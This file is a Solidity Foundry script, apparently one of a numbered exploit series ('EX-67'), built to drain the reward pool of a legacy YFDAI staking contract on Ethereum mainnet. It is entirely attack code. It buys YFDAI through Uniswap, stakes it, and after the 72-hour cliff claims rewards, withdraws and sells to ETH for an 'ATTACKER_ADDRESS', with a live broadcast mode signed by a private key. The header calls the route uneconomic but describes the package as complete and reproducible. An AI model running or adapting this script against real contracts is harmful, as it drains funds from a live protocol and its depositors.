// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// Minimal cheatcode interface (no forge-std dependency).
interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast(address signer) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}

interface IRouter {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory);
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external payable returns (uint256[] memory);
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external returns (uint256[] memory);
}

interface IOldStaking {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function claimDivs() external;
    function depositedTokens(address) external view returns (uint256);
    function stakingTime(address) external view returns (uint256);
    function getPendingDivs(address) external view returns (uint256);
    function cliffTime() external view returns (uint256);
    function getStakingAndDaoAmount() external view returns (uint256);
}

/// EX-67 — YFDAI legacy YfDAIstaking 72% APR reward-pool drain.
/// NO-GO economics: gross ceiling is the legacy 3.6065 YFDAI (~$4.45 at live ETH/USD),
/// below $5 before costs; the route also locks capital >24h (>=30.4 days at 61 YFDAI).
/// This package is complete and guarded for reproducibility; default mode is DRY_RUN.
///
/// Stages (env EX67_STAGE):
///   enter : buy exact EX67_STAKE_YFDAI via Uniswap V2 WETH->YFDAI, approve, deposit.
///   exit  : after cliff/lock, claimDivs() + withdraw(credited) + sell YFDAI->ETH.
///
/// Env names only: RPC_URL (handled by run.sh), PRIVATE_KEY (broadcast only),
///   ATTACKER_ADDRESS (dry-run), EX67_STAGE=enter|exit, EX67_STAKE_YFDAI (wei, default 61e18),
///   EX67_MIN_ETH_OUT (wei, default 1), DRY_RUN (1 default, set 0 only by run.sh --broadcast).
contract EX67Yfdai {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant YFDAI = 0xf4CD3d3Fda8d7Fd6C5a500203e38640A70Bf9577;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant OLD_STAKING = 0xbeB955A0Af41C6553221DAeC9c9BeB9B7Ec216D9;
    uint256 constant CLIFF = 72 hours;

    event PlannedEnter(address indexed staker, uint256 stakeYFDAI, uint256 wethIn, uint256 expectedCredited);
    event Entered(address indexed staker, uint256 credited, uint256 stakingTime);
    event PlannedExit(address indexed staker, uint256 withdrawAmount, uint256 pendingYFDAI, uint256 poolYFDAI, uint256 minEthOut);
    event Exited(address indexed staker, uint256 yfdaiSold, uint256 pendingYFDAI, uint256 ethDelta);

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        string memory stage = vm.envString("EX67_STAGE");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address to = vm.envOr("ATTACKER_ADDRESS", address(0));
        if (to == address(0) && pk != 0) to = vm.addr(pk);
        require(to != address(0), "ATTACKER_ADDRESS or PRIVATE_KEY required");
        require(OLD_STAKING.code.length > 0 && YFDAI.code.length > 0, "missing code");
        require(IOldStaking(OLD_STAKING).cliffTime() == CLIFF, "cliff changed");
        require(IOldStaking(OLD_STAKING).getStakingAndDaoAmount() == 0, "owner YFDAI sweep available");

        address[] memory buyPath = new address[](2);
        buyPath[0] = WETH;
        buyPath[1] = YFDAI;
        address[] memory sellPath = new address[](2);
        sellPath[0] = YFDAI;
        sellPath[1] = WETH;

        bytes32 stageHash = keccak256(bytes(stage));
        if (stageHash == keccak256(bytes("enter"))) {
            uint256 stakeAmt = vm.envOr("EX67_STAKE_YFDAI", uint256(61 ether));
            require(stakeAmt > 0 && stakeAmt <= 200 ether, "EX67_STAKE_YFDAI out of range (0,200]");
            require(IOldStaking(OLD_STAKING).depositedTokens(to) == 0, "existing stake: use a fresh address");
            uint256[] memory ins = IRouter(ROUTER).getAmountsIn(stakeAmt, buyPath);
            uint256 wethIn = ins[0];
            uint256 expectedCredited = stakeAmt - (stakeAmt * 150) / 10000;
            emit PlannedEnter(to, stakeAmt, wethIn, expectedCredited);

            if (dryRun) {
                vm.deal(to, wethIn + 10 ether);
                vm.startBroadcast(to);
            } else {
                require(pk != 0, "PRIVATE_KEY required for broadcast");
                vm.startBroadcast(pk);
            }
            IRouter(ROUTER).swapETHForExactTokens{value: wethIn}(stakeAmt, buyPath, to, block.timestamp);
            require(IERC20(YFDAI).balanceOf(to) == stakeAmt, "buy failed");
            IERC20(YFDAI).approve(OLD_STAKING, type(uint256).max);
            IOldStaking(OLD_STAKING).deposit(stakeAmt);
            vm.stopBroadcast();

            uint256 credited = IOldStaking(OLD_STAKING).depositedTokens(to);
            require(credited == expectedCredited, "unexpected credited amount");
            emit Entered(to, credited, IOldStaking(OLD_STAKING).stakingTime(to));
        } else if (stageHash == keccak256(bytes("exit"))) {
            uint256 credited = IOldStaking(OLD_STAKING).depositedTokens(to);
            require(credited > 0, "no depositedTokens for staker");
            uint256 st = IOldStaking(OLD_STAKING).stakingTime(to);
            require(block.timestamp > st + CLIFF, "72h cliff not elapsed");
            uint256 pending = IOldStaking(OLD_STAKING).getPendingDivs(to);
            require(pending > 0, "no pending rewards");
            uint256 poolBal = IERC20(YFDAI).balanceOf(OLD_STAKING);
            require(poolBal >= pending + credited, "pool cannot cover pending + principal");
            uint256 minOut = vm.envOr("EX67_MIN_ETH_OUT", uint256(1));
            require(minOut > 0, "EX67_MIN_ETH_OUT must be >0");
            emit PlannedExit(to, credited, pending, poolBal, minOut);

            uint256 balBefore;
            if (dryRun) {
                vm.deal(to, 10 ether);
                balBefore = to.balance;
                vm.startBroadcast(to);
            } else {
                require(pk != 0, "PRIVATE_KEY required for broadcast");
                balBefore = to.balance;
                vm.startBroadcast(pk);
            }
            IOldStaking(OLD_STAKING).claimDivs();
            IOldStaking(OLD_STAKING).withdraw(credited);
            uint256 yBal = IERC20(YFDAI).balanceOf(to);
            require(yBal > 0, "no YFDAI to sell");
            IERC20(YFDAI).approve(ROUTER, type(uint256).max);
            IRouter(ROUTER).swapExactTokensForETH(yBal, minOut, sellPath, to, block.timestamp);
            vm.stopBroadcast();
            emit Exited(to, yBal, pending, to.balance - balBefore);
        } else {
            revert("EX67_STAGE must be enter or exit");
        }
    }
}
